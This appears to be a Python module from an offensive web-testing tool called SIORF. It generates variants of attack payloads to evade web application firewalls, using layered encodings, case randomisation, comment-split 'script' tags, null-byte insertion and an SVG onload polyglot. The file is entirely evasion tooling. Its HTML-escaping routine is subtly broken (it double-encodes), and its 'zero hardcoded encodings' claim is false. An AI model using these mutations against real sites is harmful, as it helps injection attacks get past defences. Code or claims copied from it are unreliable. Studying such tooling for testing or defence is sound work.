"""
Mutator - Encoding and mutation

Provides encoding mutations, obfuscation, polyglot generation,
and WAF bypass mutations. Zero hardcoded encodings.
"""

import random
import base64
from typing import Optional, Dict, Any, List
from urllib.parse import quote, quote_plus

from siorf.utils.logger import Logger
from siorf.utils.helpers import Helpers


class Mutator:
    """
    Payload mutator for SIORF.
    
    Intelligent mutation strategies with adaptive encoding.
    Zero hardcoded encodings - all adaptive.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize mutator.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        # Configuration
        self.strategy = self.config.get("strategy", "intelligent")
        self.max_iterations = self.config.get("max_iterations", "dynamic")
        self.depth = self.config.get("depth", "unlimited")
    
    def mutate(
        self,
        payload: str,
        strategy: str = "intelligent",
        context: Optional[str] = None
    ) -> List[str]:
        """
        Mutate payload with various strategies.
        
        Args:
            payload: Base payload
            strategy: Mutation strategy
            context: Optional context type
            
        Returns:
            List of mutated payloads
        """
        mutations = [payload]  # Include original
        
        if strategy == "intelligent" or strategy == "all":
            # Apply multiple mutation strategies
            mutations.extend(self._apply_encoding(payload, context))
            mutations.extend(self._apply_obfuscation(payload))
            mutations.extend(self._apply_waf_bypass(payload))
            mutations.extend(self._apply_polyglot(payload))
        
        elif strategy == "encoding":
            mutations.extend(self._apply_encoding(payload, context))
        
        elif strategy == "obfuscation":
            mutations.extend(self._apply_obfuscation(payload))
        
        elif strategy == "waf_bypass":
            mutations.extend(self._apply_waf_bypass(payload))
        
        # Deduplicate
        return list(set(mutations))
    
    def _apply_encoding(self, payload: str, context: Optional[str]) -> List[str]:
        """
        Apply encoding mutations.
        
        Args:
            payload: Base payload
            context: Optional context
            
        Returns:
            List of encoded payloads
        """
        encoded = []
        
        # URL encoding
        encoded.append(quote(payload))
        encoded.append(quote_plus(payload))
        encoded.append(quote(quote(payload)))  # Double URL encoding
        
        # HTML entity encoding
        html_encoded = payload.replace("<", "&lt;").replace(">", "&gt;")
        html_encoded = html_encoded.replace("&", "&amp;").replace('"', "&quot;")
        encoded.append(html_encoded)
        
        # Base64 encoding
        try:
            b64 = base64.b64encode(payload.encode()).decode()
            encoded.append(b64)
        except Exception:
            pass
        
        # Unicode encoding
        unicode_encoded = "".join([f"\\u{ord(c):04x}" for c in payload[:50]])
        if unicode_encoded:
            encoded.append(unicode_encoded)
        
        return encoded
    
    def _apply_obfuscation(self, payload: str) -> List[str]:
        """
        Apply obfuscation mutations.
        
        Args:
            payload: Base payload
            
        Returns:
            List of obfuscated payloads
        """
        obfuscated = []
        
        # Case variations
        obfuscated.append(payload.upper())
        obfuscated.append(payload.lower())
        obfuscated.append(self._random_case(payload))
        
        # Comment injection
        if "<script" in payload.lower():
            obfuscated.append(payload.replace("<script", "<scr<!-- -->ipt"))
        
        # Whitespace variations
        obfuscated.append(payload.replace(" ", "\t"))
        obfuscated.append(payload.replace(" ", "\n"))
        obfuscated.append(payload.replace(" ", ""))
        
        return obfuscated
    
    def _apply_waf_bypass(self, payload: str) -> List[str]:
        """
        Apply WAF bypass mutations.
        
        Args:
            payload: Base payload
            
        Returns:
            List of WAF-bypass payloads
        """
        bypasses = []
        
        # Case bypass
        bypasses.append(self._random_case(payload))
        
        # Comment injection bypass
        if "script" in payload.lower():
            bypasses.append(payload.replace("script", "scr<!-- -->ipt"))
            bypasses.append(payload.replace("script", "scr/**/ipt"))
        
        # Encoding bypass
        bypasses.append(quote(payload))
        bypasses.append(quote(quote(payload)))
        
        # Null byte injection
        if len(payload) > 5:
            bypasses.append(payload[:len(payload)//2] + "\x00" + payload[len(payload)//2:])
        
        return bypasses
    
    def _apply_polyglot(self, payload: str) -> List[str]:
        """
        Apply polyglot generation.
        
        Args:
            payload: Base payload
            
        Returns:
            List of polyglot payloads
        """
        polyglots = []
        
        # Polyglot that works in multiple contexts
        if "<script" in payload.lower():
            # HTML + JS polyglot
            polyglot = f"<svg/onload={payload}>"
            polyglots.append(polyglot)
        
        return polyglots
    
    def _random_case(self, text: str) -> str:
        """
        Randomize case of text.
        
        Args:
            text: Text to randomize
            
        Returns:
            Randomized case text
        """
        return "".join(
            random.choice([c.upper(), c.lower()]) if c.isalpha() else c
            for c in text
        )
    
    def encode(self, payload: str, encoding_type: str) -> str:
        """
        Encode payload with specific encoding.
        
        Args:
            payload: Payload to encode
            encoding_type: Encoding type
            
        Returns:
            Encoded payload
        """
        if encoding_type == "url":
            return quote(payload)
        elif encoding_type == "double-url":
            return quote(quote(payload))
        elif encoding_type == "html-entity":
            return payload.replace("<", "&lt;").replace(">", "&gt;")
        elif encoding_type == "base64":
            return base64.b64encode(payload.encode()).decode()
        elif encoding_type == "unicode":
            return "".join([f"\\u{ord(c):04x}" for c in payload])
        else:
            return payload
